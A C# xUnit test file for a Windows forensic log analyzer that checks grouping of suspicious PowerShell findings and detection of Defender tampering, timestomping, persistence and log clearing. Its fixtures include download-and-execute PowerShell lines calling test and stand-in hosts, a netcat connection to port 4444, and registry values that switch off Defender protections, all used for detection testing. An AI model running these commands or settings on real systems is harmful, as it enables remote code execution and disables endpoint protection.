using LogAnalyzer.Dfir.Analysis;
using LogAnalyzer.Dfir.Model;
using Xunit;
using static LogAnalyzer.Dfir.Tests.W11;

namespace LogAnalyzer.Dfir.Tests;

/// <summary>
/// Customer run 2026-12-22 on a clean Windows: 247 findings, most of them the same facts repeated 50-140 times. One fact is told once, with the count;
/// something that differs in substance is never merged into it.
/// </summary>
public class SameFactOnceTests
{
    private const string Classic = "Windows PowerShell";

    private static string B64(string s) => Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes(s));

    private static TimelineEvent Start(double minute, string hostApp) =>
        Ev(Classic, 400, minute, "", ("Data2", "\tHostName=ConsoleHost\n\tHostApplication=" + hostApp + "\n\tEngineVersion=5.1\n"));

    /// <summary>The shape of the real management command: only the GUIDs of two temporary files change.</summary>
    private static string Winrm(Guid a, Guid b, string dest = @"c:\Windows\Temp\packer-ps-env-vars-") =>
        "$tmp_file_path = [System.IO.Path]::GetFullPath(\"$env:TEMP\\winrmcp-" + a + ".tmp\")\n$dest_file_path = [System.IO.Path]::GetFullPath(\"" + dest + b + ".ps1\")\n" +
        "$b = [System.Convert]::FromBase64String($line)";

    private static string Cmd(string script, string switches = "-EncodedCommand ") => "powershell.exe " + switches + B64(script);

    private static List<Finding> CmdFindings(params TimelineEvent[] e) => Correlation.Run(e).Where(x => x.RuleId == "PS-CMDLINE-SUSPICIOUS").ToList();

    [Fact]
    public void Starts_that_differ_only_by_temporary_file_names_are_one_finding_with_count_times_variants_and_bounded_references()
    {
        var events = Enumerable.Range(0, 139).Select(i => Start(i, Cmd(Winrm(Guid.NewGuid(), Guid.NewGuid())))).ToArray();
        var f = Assert.Single(CmdFindings(events));
        Assert.Contains("de 139 de ori", f.Description);
        Assert.Contains("139 de variante", f.Description);
        Assert.Equal(20, f.SupportingEvidence.Count);
        Assert.Equal(events[0].Locator, f.SupportingEvidence[0].Locator);
        Assert.Equal(events[^1].Locator, f.SupportingEvidence[^1].Locator);
        Assert.Equal((events[0].Time.Utc, events[^1].Time.Utc), (f.FirstSeenUtc, f.LastSeenUtc));
    }

    [Fact]
    public void An_attackers_start_among_the_management_ones_stays_visible()
    {
        var ok = Enumerable.Range(0, 30).Select(i => Start(i, Cmd(Winrm(Guid.NewGuid(), Guid.NewGuid())))).ToList();
        foreach (var odd in new[]
        {
            Cmd(Winrm(Guid.NewGuid(), Guid.NewGuid()), "-WindowStyle Hidden -EncodedCommand "),                         // another switch
            Cmd(Winrm(Guid.NewGuid(), Guid.NewGuid(), @"c:\Users\Public\")),                                             // another destination
            Cmd(Winrm(Guid.NewGuid(), Guid.NewGuid()) + "\nIEX (iwr http://198.51.100.7/a)"),                            // another decoded payload
            Cmd(Winrm(Guid.NewGuid(), Guid.NewGuid()) + "\n# " + new string('x', 3000) + "\nIEX (iwr http://evil.example/b)"),   // differs only after 2000 characters
        })
            Assert.Equal(2, CmdFindings([.. ok, Start(99, odd)]).Count);
        // and two URLs that differ only by a GUID are two payloads
        var url = (string id) => Start(1, Cmd("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/" + id + "')"));
        Assert.Equal(2, CmdFindings(url(Guid.NewGuid().ToString()), url(Guid.NewGuid().ToString())).Count);
    }

    [Theory]
    [InlineData(@"%TEMP%\tmp1A2B.tmp", @"%TEMP%\tmpFFFF.tmp", true)]
    [InlineData(@"c:\windows\temp\k3jd9fsa.x2p", @"c:\windows\temp\p0qmz71b.aaq", false)]   // the extension is part of the command
    [InlineData(@"c:\windows\temp\k3jd9fsa.x2p", @"c:\windows\temp\p0qmz71b.x2p", true)]
    [InlineData(@"c:\windows\temp\payload1.exe", @"c:\windows\temp\payload2.exe", false)]
    [InlineData(@"c:\tools\tmp1A2B.tmp", @"c:\tools\tmpFFFF.tmp", false)]
    [InlineData("schtasks /run /tn x-11111111-2222-3333-4444-555555555555", "schtasks /run /tn x-99999999-2222-3333-4444-555555555555", true)]
    [InlineData("[Type]::GetTypeFromCLSID('11111111-2222-3333-4444-555555555555')", "[Type]::GetTypeFromCLSID('99999999-2222-3333-4444-555555555555')", false)]
    [InlineData("iwr 11111111-2222-3333-4444-555555555555.evil.example", "iwr 99999999-2222-3333-4444-555555555555.evil.example", false)]
    [InlineData(@"\\srv\share\11111111-2222-3333-4444-555555555555.ps1", @"\\srv\share\99999999-2222-3333-4444-555555555555.ps1", false)]
    [InlineData("nc 198.51.100.7 4444", "nc 198.51.100.8 4444", false)]
    [InlineData("x FromBase64String('QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=')", "x FromBase64String('qujdrevgr0hjsktmtu5puffsu1rvvldyWVo=')", false)]
    public void Only_GUIDs_and_random_temporary_names_are_ignored_in_the_key(string a, string b, bool same) =>
        Assert.Equal(same, GroupKeys.Command(a) == GroupKeys.Command(b));

    [Fact]
    public void Two_accounts_are_two_findings()
    {
        var a = Start(0, Cmd(Winrm(Guid.NewGuid(), Guid.NewGuid())));
        var other = Start(1, Cmd(Winrm(Guid.NewGuid(), Guid.NewGuid())));
        var b = new TimelineEvent { Time = other.Time, Source = other.Source, EventId = other.EventId, EvidenceId = other.EvidenceId, Locator = other.Locator, Fields = other.Fields, Summary = other.Summary, User = "intrus" };
        Assert.Equal(2, CmdFindings(a, b).Count);
    }

    [Fact]
    public void Repeated_history_lines_are_one_finding_and_a_different_address_another()
    {
        var line = (int n, string url) => Row("PsReadLineHistory", n, f: [("Command", ""), ("RawLine", $"IEX (New-Object Net.WebClient).DownloadString('{url}')"), ("Line", n.ToString()), ("Profile", "user")]);
        var events = Enumerable.Range(1, 8).Select(i => line(i, "http://198.51.100.7/a")).Append(line(9, "http://198.51.100.8/a"))
            .Select(e => new TimelineEvent { Time = e.Time, Source = e.Source, EventId = "Command", EvidenceId = e.EvidenceId, Locator = e.Locator, Fields = e.Fields, Summary = e.Summary }).ToArray();
        var found = Correlation.Run(events).Where(x => x.RuleId == "PS-HISTORY-SUSPICIOUS").ToList();
        Assert.Equal(2, found.Count);
        Assert.Contains(found, x => x.Description.Contains("de 8 ori") && x.SupportingEvidence.Count == 8);
    }

    private const string Defender = "Microsoft-Windows-Windows Defender/Operational";
    private const string Root = @"HKLM\SOFTWARE\Microsoft\Windows Defender\";

    /// <summary>Direction of every value the DEF-TAMPER list names (Microsoft's documentation of Set-MpPreference / the policy CSP). Unknown direction = not a weakening.</summary>
    [Theory]
    [InlineData(@"Exclusions\Paths\C:\Tools = 0x0", true)]
    [InlineData(@"Exclusions\Extensions\.exe = 0x0", true)]
    [InlineData(@"Exclusions\Processes\x.exe = 0x0", true)]
    [InlineData(@"Exclusions\DisableAutoExclusions = 0x1", false)]   // 1 turns the automatic server-role exclusions OFF: stricter
    [InlineData(@"Exclusions\DisableAutoExclusions = 0x0", false)]
    [InlineData(@"Real-Time Protection\DisableRealtimeMonitoring = 0x1", true)]
    [InlineData(@"Real-Time Protection\DisableRealtimeMonitoring = 0x0", false)]
    [InlineData(@"Real-Time Protection\DisableBehaviorMonitoring = 0x1", true)]
    [InlineData(@"Real-Time Protection\DisableIOAVProtection = 0x1", true)]
    [InlineData(@"Real-Time Protection\DisableScriptScanning = 0x1", true)]
    [InlineData(@"Real-Time Protection\DisableOnAccessProtection = 0x1", true)]
    [InlineData(@"DisableAntiSpyware = 0x1", true)]
    [InlineData(@"DisableAntiVirus = 0x1", true)]
    [InlineData(@"DisableAntiVirus = 0x0", false)]
    [InlineData(@"SpyNet\DisableBlockAtFirstSeen = 0x1", true)]
    [InlineData(@"Scan\DisableArchiveScanning = 0x1", true)]
    [InlineData(@"Features\TamperProtection = 0x4", true)]
    [InlineData(@"Features\TamperProtection = 0x5", false)]
    [InlineData(@"SpyNet\SpynetReporting = 0x0", true)]
    [InlineData(@"SpyNet\SpynetReporting = 0x2", false)]
    public void Only_a_value_that_weakens_Defender_is_tampering(string value, bool weakens) =>
        Assert.Equal(weakens, Correlation.Run([Ev(Defender, 5007, 0, "", ("New Value", Root + value))]).Any(x => x.RuleId == "DEF-TAMPER"));

    [Fact]
    public void Drives_folders_extensions_and_programs_excluded_are_named_by_their_own_words()
    {
        TimelineEvent V(string v) => Ev(Defender, 5007, 0, "", ("New Value", Root + v));
        var f = Assert.Single(Correlation.Run([V(@"Exclusions\DisableAutoExclusions = 0x1"), V(@"Exclusions\Paths\C:\ = 0x0"), V(@"Exclusions\Paths\D:\ = 0x0"),
            V(@"Exclusions\Paths\E:\lab = 0x0"), V(@"Exclusions\Extensions\.tmp = 0x0"), V(@"Exclusions\Processes\x.exe = 0x0")]), x => x.RuleId == "DEF-TAMPER");
        Assert.Contains("discurile C: și D: (un disc întreg", f.PlainWhat);
        Assert.Contains(@"folderul „E:\lab”", f.PlainWhat);
        Assert.Contains("extensia „.tmp”", f.PlainWhat);
        Assert.Contains("programul „x.exe”", f.PlainWhat);
        Assert.DoesNotContain("DisableAutoExclusions", f.Description);
    }

    [Fact]
    public void The_incident_chain_tells_UTC_and_a_repeated_step_once()
    {
        Finding S(double m, string title) => Other("X", Severity.High, m, description: title);
        var steps = new[] { S(0, "a"), S(1, "a"), S(2, "a") };
        var text = Correlation.ChainSteps(steps);
        // wave 8: the steps tell the time of the case's clock, with its day
        using var clock = LogAnalyzer.Dfir.Language.CaseClock.Use(TimeZoneInfo.Utc);
        Assert.Matches(@"^\[\d{4}-\d\d-\d\d \d\d:\d\d UTC\] .* \(3 ori, ultima la \d{4}-\d\d-\d\d \d\d:\d\d UTC\)$", Correlation.ChainSteps(steps));
    }

    private static readonly DateTime Install = new(2026, 12, 14, 0, 10, 0, DateTimeKind.Utc);

    private static TimelineEvent Mft(int n, string path, DateTime fnCreated)
    {
        static string T(DateTime t) => t.ToString("yyyy-MM-dd'T'HH:mm:ss.fffffff'Z'", System.Globalization.CultureInfo.InvariantCulture);
        return new TimelineEvent
        {
            Time = Timestamp.FromUtc(fnCreated, "", "test"), Source = "MFT", EvidenceId = "EV-MFT", Locator = $"record={n}", Summary = "t", Path = path,
            Fields = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase)
            {
                ["Category"] = "mismatch", ["FileId"] = "0x" + (1000 + n).ToString("x16"), ["SiCreated"] = T(new DateTime(2024, 1, 1, 0, 0, 0, DateTimeKind.Utc).AddMinutes(n)),
                ["FnCreated"] = T(fnCreated), ["SiMftModified"] = T(fnCreated.AddSeconds(1)),
            },
        };
    }

    private static List<Finding> Timestomp(List<TimelineEvent> events) => Wp14Rules.Run(events, () => $"F-{Guid.NewGuid():N}", new Wp14Input()).Where(x => x.RuleId == "NTFS-TIMESTOMP").ToList();

    [Fact]
    public void An_installed_folder_is_one_Low_finding_and_a_file_added_later_or_alone_stays_its_own()
    {
        const string Kit = @"\ProgramData\Windows App Certification Kit\";
        var events = Enumerable.Range(0, 5000).Select(i => Mft(i, $@"{Kit}sub{i % 7}\f{i:D4}.dll", Install.AddMilliseconds(i * 20))).ToList();
        events.Add(Mft(6001, Kit + "evil.exe", Install.AddHours(5)));
        events.Add(Mft(6002, @"\Users\user\Downloads\x.exe", Install));
        var found = Timestomp(events);
        Assert.Equal(3, found.Count);
        var burst = Assert.Single(found, x => x.Severity == Severity.Low);
        Assert.Contains("5.000 de fișiere", burst.Title);
        // the first 19 by age and the last one, then the 20 programs that the text names: the same first 19 and one more
        Assert.Equal(21, burst.SupportingEvidence.Count);
        var cited = burst.SupportingEvidence.Select(x => x.Locator).ToList();
        Assert.Equal(cited.Distinct(), cited);
        Assert.All(Enumerable.Range(0, 20).Append(4999), n => Assert.Contains($"record={n}", cited));
        Assert.Contains("Analysis/timeline.csv", burst.Description);
        Assert.Contains(found, x => x.Severity == Severity.Medium && x.File == Kit + "evil.exe");
        Assert.Contains(found, x => x.Severity == Severity.Medium && x.File.EndsWith("x.exe", StringComparison.Ordinal));
    }

    [Fact]
    public void Nineteen_files_or_files_added_over_hours_are_not_a_burst()
    {
        var few = Enumerable.Range(0, 19).Select(i => Mft(i, $@"\ProgramData\Kit\f{i}.dll", Install.AddSeconds(i))).ToList();
        Assert.Equal(19, Timestomp(few).Count);
        var slow = Enumerable.Range(0, 30).Select(i => Mft(i, $@"\ProgramData\Kit\f{i}.dll", Install.AddMinutes(i * 5))).ToList();
        Assert.Equal(30, Timestomp(slow).Count);
    }

    private static Finding Seen(string id, string rule, string title, Severity severity, string file, string locator = "row") => new()
    {
        FindingId = id, RuleId = rule, Title = title + ": " + (rule.Contains("TASK") ? @"\primer" : "nginx"), Severity = severity, File = file, Description = "d",
        SupportingEvidence = [new EvidenceRef("EV-" + id, locator, "d")],
    };

    [Fact]
    public void Arguments_that_split_differently_are_two_different_things()
    {
        var all = new[]
        {
            Seen("F-0001", "PERSIST-RUNKEY-USERPATH", "Pornire automată dintr-o locație în care conturi fără drepturi de administrator pot scrie", Severity.High, @"C:\ProgramData\a.exe ""a b"" c"),
            Seen("F-0002", "PERSIST-RUNKEY-USERPATH", "Pornire automată dintr-o locație în care conturi fără drepturi de administrator pot scrie", Severity.High, @"C:\ProgramData\a.exe a ""b c"""),
        };
        Assert.All(SameObjectMerge.Merge(all, []).Findings, f => Assert.Single(f.Limitations, l => l.StartsWith("Vederile diferă", StringComparison.Ordinal)));
    }

    private const string Nssm = @"C:\ProgramData\Chocolatey\lib\NSSM\tools\nssm.exe";

    private static TimelineEvent Row4698(string command) => new()
    {
        Time = Timestamp.FromUtc(T0, "", "test"), Source = "EventLog:Security", EventId = "4698", EvidenceId = "EV-F-0003", Locator = "row", Summary = "t", Host = "LAB-PC",
        Fields = new Dictionary<string, string> { ["TaskContent"] = $"<Task><Actions><Exec><Command>{command}</Command></Exec></Actions></Task>" },
    };

    [Fact]
    public void A_service_and_a_task_seen_by_several_views_are_one_finding_each_with_the_highest_severity_and_every_reference()
    {
        var all = new List<Finding>
        {
            Seen("F-0001", "PERSIST-SERVICE-CONFIG", "Serviciu configurat dintr-o locație în care utilizatorii pot scrie", Severity.High, Nssm),
            Seen("F-0002", "LIVE-SERVICE-USERPATH", "Serviciu configurat dintr-o locație în care utilizatorii pot scrie", Severity.High, Nssm.ToLowerInvariant(), "Services[nginx]"),
            Seen("F-0003", "PERSIST-TASK", "Activitate planificată care pornește dintr-o locație în care utilizatorii pot scrie", Severity.High, ""),
            Seen("F-0004", "PERSIST-TASK-CONFIG", "Activitate planificată care rulează dintr-o locație în care utilizatorii pot scrie", Severity.Medium, @"C:\ProgramData\Primer\primer.exe"),
            Seen("F-0005", "LIVE-TASK-USERPATH", "Activitate planificată care rulează dintr-o locație în care utilizatorii pot scrie", Severity.High, @"C:\ProgramData\Primer\primer.exe", @"Tasks[\primer]"),
        };
        all.Add(new Finding { FindingId = "F-0009", RuleId = "INCIDENT-CHAIN", Title = "c", Description = "d", RelatedFindingIds = ["F-0001", "F-0002", "F-0003", "F-0004"] });
        var merged = SameObjectMerge.Merge(all, [Row4698(@"%ProgramData%\Primer\primer.exe")]).Findings;
        Assert.Equal(["F-0001", "F-0003", "F-0009"], merged.Select(f => f.FindingId));
        Assert.All(merged.Take(2), f => Assert.Equal(Severity.High, f.Severity));
        Assert.Equal(2, merged[0].SupportingEvidence.Count);
        Assert.Equal(3, merged[1].SupportingEvidence.Count);
        Assert.Contains(merged[0].Limitations, l => l.Contains("nu sunt surse independente"));
        Assert.Equal(["F-0001", "F-0003"], merged[2].RelatedFindingIds);
    }

    [Fact]
    public void Another_program_behind_the_same_name_stays_a_second_finding_and_both_say_so()
    {
        var all = new[]
        {
            Seen("F-0001", "PERSIST-SERVICE-CONFIG", "Serviciu configurat dintr-o locație în care utilizatorii pot scrie", Severity.High, Nssm),
            Seen("F-0002", "LIVE-SERVICE-USERPATH", "Serviciu configurat dintr-o locație în care utilizatorii pot scrie", Severity.High, @"C:\ProgramData\evil.exe", "Services[nginx]"),
        };
        var merged = SameObjectMerge.Merge(all, []).Findings;
        Assert.Equal(2, merged.Count);
        Assert.All(merged, f => Assert.Single(f.Limitations, l => l.StartsWith("Vederile diferă", StringComparison.Ordinal)));
        SameObjectMerge.Merge(merged, []);   // the pipeline runs the step again: the sentence is not doubled
        Assert.All(merged, f => Assert.Single(f.Limitations));
    }

    [Fact]
    public void A_stored_Medium_task_seen_High_in_the_snapshot_stays_High()
    {
        const string T = "Activitate planificată care rulează dintr-o locație în care utilizatorii pot scrie";
        var merged = Assert.Single(SameObjectMerge.Merge(
        [
            Seen("F-0004", "PERSIST-TASK-CONFIG", T, Severity.Medium, @"C:\ProgramData\p.exe"),
            Seen("F-0005", "LIVE-TASK-USERPATH", T, Severity.High, @"""C:\ProgramData\p.exe""", @"Tasks[\primer]"),
        ], []).Findings);
        Assert.Equal(("F-0004", Severity.High), (merged.FindingId, merged.Severity));
    }

    private const string Firewall = "Microsoft-Windows-Windows Firewall With Advanced Security/Firewall";

    [Fact]
    public void Rules_deleted_by_the_firewall_service_itself_are_told_but_not_detected_and_by_anything_else_are()
    {
        int n = 0;   // consecutive numbers: other test classes take numbers from Ev at the same time, and a missing record makes the log no longer whole
        TimelineEvent D(double m, string app, string user)
        {
            var e = Ev(Firewall, 2059, m, "", ("ModifyingApplication", app), ("ModifyingUser", user), ("Store Type", "12"));
            return new() { Time = e.Time, Source = e.Source, EventId = e.EventId, Provider = e.Provider, EvidenceId = e.EvidenceId, Locator = $"EventRecordID={++n}", Fields = e.Fields, Summary = e.Summary };
        }
        var own = D(0, @"C:\Windows\System32\svchost.exe", "S-1-5-19");
        AntiForensicCheck Check(params TimelineEvent[] e) => AntiForensics.Evaluate(e, []).Single(c => c.Id == "AF16");
        var check = Check(own, D(1, @"C:\Windows\System32\svchost.exe", "S-1-5-18"));
        Assert.Equal(AntiForensicResult.NotDetected, check.Result);
        Assert.Contains("2 ștergeri", check.Reason);
        Assert.Contains("svchost.exe", check.Reason);
        Assert.Equal(2, check.Evidence.Count);
        foreach (var odd in new[] { D(2, @"C:\Windows\System32\netsh.exe", "S-1-5-18"), D(2, @"C:\ProgramData\svchost.exe", "S-1-5-18"), D(2, @"C:\Windows\System32\svchost.exe", "S-1-5-21-1-2-3-1001") })
            Assert.Equal(AntiForensicResult.Detected, Check(own, odd).Result);
    }

    [Fact]
    public void With_no_EVTX_file_nothing_is_said_about_every_file()
    {
        var events = new[] { Sec(4624, 0) };
        foreach (var id in new[] { "AF02", "AF03", "AF04" })
        {
            var c = AntiForensics.Evaluate(events, [], evtxFiles: 0).Single(x => x.Id == id);
            Assert.Equal((AntiForensicResult.Undetermined, "Niciun fișier EVTX în caz."), (c.Result, c.Reason));
            Assert.Equal(AntiForensicResult.NotDetected, AntiForensics.Evaluate(events, [], evtxFiles: 1).Single(x => x.Id == id).Result);
        }
    }

    private static TimelineEvent OnHost(TimelineEvent e, string host) => new()
    {
        Time = e.Time, Source = e.Source, EventId = e.EventId, Provider = e.Provider, EvidenceId = e.EvidenceId, Locator = e.Locator, Fields = e.Fields, Summary = e.Summary, Host = host,
    };

    [Fact]
    public void A_clear_made_under_the_former_name_is_told_with_both_names_and_counted_apart()
    {
        var old = OnHost(Sec(1102, 0, ("SubjectUserName", "packer")), "OLDNAME");
        var now = OnHost(Sec(4624, 3 * 24 * 60 + 5), "NEWNAME");
        var mine = OnHost(Sec(1102, 4 * 24 * 60, ("SubjectUserName", "x")), "NEWNAME");
        var f = Assert.Single(Correlation.Run([old, now, mine]), x => x.RuleId == "LOG-TAMPER");
        Assert.Contains("o ștergere făcută pe când stația se numea OLDNAME", f.Description);
        Assert.Contains("cu 3 zile înainte de primul eveniment sub numele de acum, NEWNAME", f.Description);
        Assert.Contains("Sub numele de acum: o ștergere", f.Description);
        // records of two stations mixed in one file are not a rename
        var mixed = Correlation.Run([OnHost(Sec(4624, -5), "NEWNAME"), old, now, mine]);
        Assert.DoesNotContain("se numea", Assert.Single(mixed, x => x.RuleId == "LOG-TAMPER").Description);
    }

    private static TimelineEvent Pnp(int minute, string instance, string name) => Ev("Microsoft-Windows-Kernel-PnP/Configuration", 400, minute, "Microsoft-Windows-Kernel-PnP",
        ("DeviceInstanceId", instance), ("ClassGuid", "{4d36e972-e325-11ce-bfc1-08002be10318}"), ("DriverName", name));

    [Fact]
    public void One_virtual_adapter_is_one_finding_with_the_count_and_the_debug_adapter_is_not_a_card_somebody_added()
    {
        var events = Enumerable.Range(0, 5).Select(i => Pnp(i, $@"VMBUS\{{f8615163}}\{{{i}}}", "wnetvsc.inf"))
            .Append(Pnp(6, @"ROOT\KDNIC\0000", "kdnic.inf")).Append(Pnp(7, @"ROOT\KDNIC\0000", "kdnic.inf"))
            .Append(Pnp(8, @"USB\VID_0BDA&PID_8153\1", "rtl.inf")).Append(Pnp(9, @"USB\VID_0BDA&PID_8153\2", "rtl.inf")).ToList();
        var found = Wp14Rules.Run(events, () => $"F-{Guid.NewGuid():N}", new Wp14Input { Scope = new CaseScope { Network = NetworkCategory.StandalonePc } })
            .Where(x => x.RuleId == "AIRGAP-NIC-ADDED").ToList();
        Assert.Equal(4, found.Count);
        Assert.Contains("de 5 ori", Assert.Single(found, x => x.Title.EndsWith("wnetvsc.inf", StringComparison.Ordinal)).Description);
        var debug = Assert.Single(found, x => x.Title.Contains("kdnic", StringComparison.Ordinal));
        Assert.Equal(Severity.Info, debug.Severity);
        Assert.Contains("orice Windows", debug.PlainWhat);
    }
}
